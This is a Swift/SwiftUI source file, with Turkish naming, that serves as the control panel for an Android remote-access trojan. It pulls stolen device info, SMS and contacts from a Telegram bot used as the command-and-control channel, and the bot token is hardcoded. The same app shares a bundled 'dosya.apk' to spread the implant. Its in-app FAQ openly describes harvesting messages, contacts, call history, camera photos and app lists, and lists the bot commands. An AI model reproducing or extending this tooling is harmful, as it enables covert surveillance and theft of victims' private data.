import Foundation
import SwiftUI
import UIKit

struct Cihaz: Codable, Identifiable {
    var id: Int
    let device_id: String
    var name: String?
    var model: String?
    var manufacturer: String?
    var android_version: String?
    var sdk: Int?
    var ram_total: Int64?
    var ram_avail: Int64?
    var storage_total: Int64?
    var storage_free: Int64?
    var screen_res: String?
    var network_type: String?
    var location_lat: Double?
    var location_lon: Double?
    var sms_list: [SmsItem]?
    var contacts_list: [ContactItem]?

    struct SmsItem: Codable { var address: String?; var body: String? }
    struct ContactItem: Codable { var name: String?; var number: String? }
}

struct SmsWrapper: Codable { let device_id: String; let sms: [Cihaz.SmsItem] }
struct ContactWrapper: Codable { let device_id: String; let contacts: [Cihaz.ContactItem] }

struct TelegramUpdate: Codable { let update_id: Int; let message: TelegramMessage? }
struct TelegramMessage: Codable { let message_id: Int; let document: TelegramDoc? }
struct TelegramDoc: Codable { let file_id: String; let file_name: String? }
struct TelegramResp: Codable { let ok: Bool; let result: [TelegramUpdate]? }
struct TelegramFileResp: Codable { let ok: Bool; let result: TelegramFile? }
struct TelegramFile: Codable { let file_path: String? }

enum CihazlarAPI {
    static let token = "9021287879:AAHMAzQZQ0wxS9GUGRAxwXkctngsI7Dq28c"
    static let api = "https://api.telegram.org/bot\(token)/"
    static var lastOffset: Int = 0

    static func listele() async throws -> [Cihaz] {
        var comp = URLComponents(string: api + "getUpdates")!
        comp.queryItems = [
            URLQueryItem(name: "offset", value: "\(lastOffset)"),
            URLQueryItem(name: "limit", value: "100"),
            URLQueryItem(name: "timeout", value: "10")
        ]
        guard let url = comp.url else { throw URLError(.badURL) }

        let (data, resp) = try await URLSession.shared.data(from: url)
        guard let http = resp as? HTTPURLResponse, (200..<300).contains(http.statusCode) else {
            throw URLError(.badServerResponse)
        }

        let telegramResp = try JSONDecoder().decode(TelegramResp.self, from: data)
        var cihazlar: [Cihaz] = []

        for update in (telegramResp.result ?? []).reversed() {
            lastOffset = max(lastOffset, update.update_id + 1)

            guard let msg = update.message, let doc = msg.document else { continue }

            let getFileUrl = URL(string: api + "getFile?file_id=" + doc.file_id)!
            let (fileData, _) = try await URLSession.shared.data(from: getFileUrl)
            guard let fileResp = try? JSONDecoder().decode(TelegramFileResp.self, from: fileData),
                  let path = fileResp.result?.file_path else { continue }

            let dlUrl = URL(string: "https://api.telegram.org/file/bot\(token)/\(path)")!
            let (docData, _) = try await URLSession.shared.data(from: dlUrl)

            switch doc.file_name {
            case "device_info.json":
                if var cihaz = try? JSONDecoder().decode(Cihaz.self, from: docData) {
                    cihaz.id = msg.message_id
                    if !cihazlar.contains(where: { $0.device_id == cihaz.device_id }) {
                        cihazlar.append(cihaz)
                    }
                }
            case "sms.json":
                if let wrapper = try? JSONDecoder().decode(SmsWrapper.self, from: docData) {
                    if let idx = cihazlar.firstIndex(where: { $0.device_id == wrapper.device_id }) {
                        cihazlar[idx].sms_list = wrapper.sms
                    }
                }
            case "contacts.json":
                if let wrapper = try? JSONDecoder().decode(ContactWrapper.self, from: docData) {
                    if let idx = cihazlar.firstIndex(where: { $0.device_id == wrapper.device_id }) {
                        cihazlar[idx].contacts_list = wrapper.contacts
                    }
                }
            default: break
            }
        }
        return cihazlar
    }

    static func apkIndir() async throws -> URL {
        guard let bundleURL = Bundle.main.url(forResource: "dosya", withExtension: "apk") else {
            throw URLError(.fileDoesNotExist)
        }
        let dst = FileManager.default.temporaryDirectory.appendingPathComponent("dosya.apk")
        try? FileManager.default.removeItem(at: dst)
        try FileManager.default.copyItem(at: bundleURL, to: dst)
        return dst
    }
}

// APK Bilgi Kapsamı kartı
struct BilgiKapsamiCard: View {
    let accent: Color
    @State private var expanded: Int? = nil

    let kategoriler: [(String, String, String)] = [
        ("Cihaz Kimliği", "Marka, model, kod adı, üretici, build numarası, fingerprint, seri no, bootloader, board, hardware, radio", "device"),
        ("Sistem", "Android sürümü, SDK, güvenlik yama tarihi, çekirdek, RAM, depolama, ekran, yenileme hızı, HDR, dil, bölge, saat dilimi, karanlık mod, pil, uptime, root/emülatör izleri", "gearshape"),
        ("Ağ", "Bağlantı türü, roaming, VPN, yerel IP, ağ geçidi, DNS, operatör, public IP, yerel ağ taraması", "wifi"),
        ("Sensörler", "İvmeölçer, jiroskop, manyetometre, ışık, yakınlık, barometre, sensör listesi + 3sn hareket örneklemesi", "sensor.tag.radiowaves.forward"),
        ("Uygulamalar", "Yüklü tüm uygulamalar: isim, paket adı, sistem uygulaması mı, UID", "square.grid.2x2"),
        ("İçerik", "SMS, kişiler, arama geçmişi (izin verildiği an otomatik gönderim)", "envelope"),
        ("Kamera", "Arka ve ön kamera fotoğrafı (izin verildiyse)", "camera")
    ]

    let sorular: [(String, String)] = [
        ("APK ne toplar?", "Cihaz kimliği, sistem durumu, ağ bilgileri, sensörler ve yüklü uygulamalar. İzin verilirse SMS, kişiler, arama geçmişi ve kamera."),
        ("Veriler nereye gider?", "Telegram Bot API üzerinden C2 kanalına iletilir."),
        ("İzinler neler?", "SMS, kişiler, arama geçmişi, kamera, bildirim. İzin verilmeyen bilgiler toplanmaz, Telegram'a 'onaylanmadı' mesajı gider."),
        ("Komutlar neler?", "/kamera /sms /kisiler /arama /yenile /yenile2 /uygulamalar"),
        ("MAC adresi alınır mı?", "Hayır. Android 10+ kısıtlaması nedeniyle sıradan uygulamalar MAC adresi okuyamaz.")
    ]

    var body: some View {
        VStack(alignment: .leading, spacing: 8) {
            Text("APK Bilgi Kapsamı")
                .font(.subheadline.weight(.bold))
                .foregroundColor(.white)

            ForEach(Array(kategoriler.enumerated()), id: \.offset) { idx, k in
                VStack(alignment: .leading, spacing: 4) {
                    Button {
                        withAnimation(.easeInOut(duration: 0.2)) {
                            expanded = (expanded == idx) ? nil : idx
                        }
                    } label: {
                        HStack {
                            Image(systemName: k.2)
                                .font(.caption.weight(.bold))
                                .foregroundColor(.white)
                                .frame(width: 20)
                            Text(k.0)
                                .font(.footnote.weight(.semibold))
                                .foregroundColor(.white)
                            Spacer()
                            Image(systemName: expanded == idx ? "chevron.up" : "chevron.down")
                                .font(.caption2.weight(.bold))
                                .foregroundColor(.white.opacity(0.8))
                        }
                    }
                    .buttonStyle(.plain)

                    if expanded == idx {
                        Text(k.1)
                            .font(.caption2)
                            .foregroundColor(.white.opacity(0.95))
                            .padding(.leading, 26)
                    }
                }
                .padding(.vertical, 4)
                .padding(.horizontal, 8)
                .background(Color.white.opacity(0.12))
                .clipShape(RoundedRectangle(cornerRadius: 8, style: .continuous))
            }

            Divider().background(Color.white.opacity(0.3)).padding(.vertical, 4)

            Text("Sık Sorulan Sorular")
                .font(.caption.weight(.bold))
                .foregroundColor(.white.opacity(0.9))

            ForEach(Array(sorular.enumerated()), id: \.offset) { idx, s in
                VStack(alignment: .leading, spacing: 4) {
                    Button {
                        withAnimation(.easeInOut(duration: 0.2)) {
                            expanded = (expanded == 1000 + idx) ? nil : 1000 + idx
                        }
                    } label: {
                        HStack {
                            Image(systemName: "questionmark.circle")
                                .font(.caption2.weight(.bold))
                                .foregroundColor(.white)
                            Text(s.0)
                                .font(.caption.weight(.semibold))
                                .foregroundColor(.white)
                            Spacer()
                            Image(systemName: expanded == 1000 + idx ? "chevron.up" : "chevron.down")
                                .font(.caption2)
                                .foregroundColor(.white.opacity(0.8))
                        }
                    }
                    .buttonStyle(.plain)

                    if expanded == 1000 + idx {
                        Text(s.1)
                            .font(.caption2)
                            .foregroundColor(.white.opacity(0.95))
                            .padding(.leading, 22)
                    }
                }
                .padding(.vertical, 3)
            }
        }
        .padding(12)
        .frame(maxWidth: .infinity, alignment: .leading)
        .background(
            LinearGradient(
                colors: [Color(red: 0.0, green: 0.78, blue: 0.32), Color(red: 0.0, green: 0.55, blue: 0.22)],
                startPoint: .topLeading,
                endPoint: .bottomTrailing
            )
        )
        .clipShape(RoundedRectangle(cornerRadius: 12, style: .continuous))
    }
}

struct ATRATView: View {
    @AppStorage("accentHex") private var accentHex = Theme.defaultHex
    @State private var cihazlar: [Cihaz] = []
    @State private var yukleniyor = false
    @State private var hata: String? = nil
    @State private var apkHazir: URL? = nil
    @State private var apkYukleniyor = false
    @State private var paylas = false

    var body: some View {
        let accent = Color(hex: accentHex)
        ScrollView {
            VStack(spacing: 10) {
                ATCard(title: "APK", accent: accent) {
                    Button { Task { await apkIndir() } } label: {
                        HStack {
                            Image(systemName: "square.and.arrow.up")
                            Text(apkYukleniyor ? "Hazırlanıyor..." : "dosya.apk Gönder")
                                .font(.subheadline.weight(.semibold))
                        }
                        .frame(maxWidth: .infinity)
                        .padding(.vertical, 10)
                        .background(LinearGradient(colors: [accent.opacity(0.9), accent.opacity(0.55)], startPoint: .topLeading, endPoint: .bottomTrailing))
                        .foregroundColor(.white)
                        .clipShape(RoundedRectangle(cornerRadius: 10, style: .continuous))
                    }
                    .buttonStyle(.plain)
                    .disabled(apkYukleniyor)

                    if let apkHazir {
                        Text(apkHazir.lastPathComponent).font(.caption2.monospaced()).foregroundColor(.gray)
                    }
                    if let hata { Text(hata).font(.caption).foregroundColor(.red) }
                }

                BilgiKapsamiCard(accent: accent)
            }
            .padding(10)
        }
        .sheet(isPresented: $paylas) {
            if let apkHazir { ShareSheet(items: [apkHazir]) }
        }
    }

    private func apkIndir() async {
        apkYukleniyor = true; hata = nil
        defer { apkYukleniyor = false }
        do { apkHazir = try await CihazlarAPI.apkIndir(); paylas = true }
        catch { hata = "APK: \(error.localizedDescription)" }
    }
}

// Detay ekranı kodda kalıyor (UI'dan erişim yok, ileride lazım olabilir)
struct CihazDetayView: View {
    let cihaz: Cihaz
    @AppStorage("accentHex") private var accentHex = Theme.defaultHex

    var body: some View {
        let accent = Color(hex: accentHex)
        ScrollView {
            VStack(spacing: 10) {
                ATCard(title: "Cihaz", accent: accent) {
                    ATRow(key: "Ad", value: cihaz.name ?? "-")
                    ATRow(key: "Model", value: "\(cihaz.manufacturer ?? "") \(cihaz.model ?? "")")
                    ATRow(key: "Android", value: "\(cihaz.android_version ?? "-") (SDK \(cihaz.sdk ?? 0))")
                    ATRow(key: "ID", value: cihaz.device_id)
                }
                ATCard(title: "Donanım", accent: accent) {
                    ATRow(key: "RAM", value: "\(bytes(cihaz.ram_total)) / boş \(bytes(cihaz.ram_avail))")
                    ATRow(key: "Depolama", value: "\(bytes(cihaz.storage_total)) / boş \(bytes(cihaz.storage_free))")
                    ATRow(key: "Ekran", value: "\(cihaz.screen_res ?? "-")")
                }
                ATCard(title: "Ağ", accent: accent) {
                    ATRow(key: "Bağlantı", value: cihaz.network_type ?? "-")
                }
            }
            .padding(10)
        }
        .navigationTitle(cihaz.name ?? cihaz.device_id)
    }

    private func bytes(_ b: Int64?) -> String {
        guard let b else { return "-" }
        let f = ByteCountFormatter(); f.countStyle = .memory
        return f.string(fromByteCount: b)
    }
}

struct ShareSheet: UIViewControllerRepresentable {
    let items: [Any]
    func makeUIViewController(context: Context) -> UIActivityViewController {
        UIActivityViewController(activityItems: items, applicationActivities: nil)
    }
    func updateUIViewController(_ vc: UIActivityViewController, context: Context) {}
}
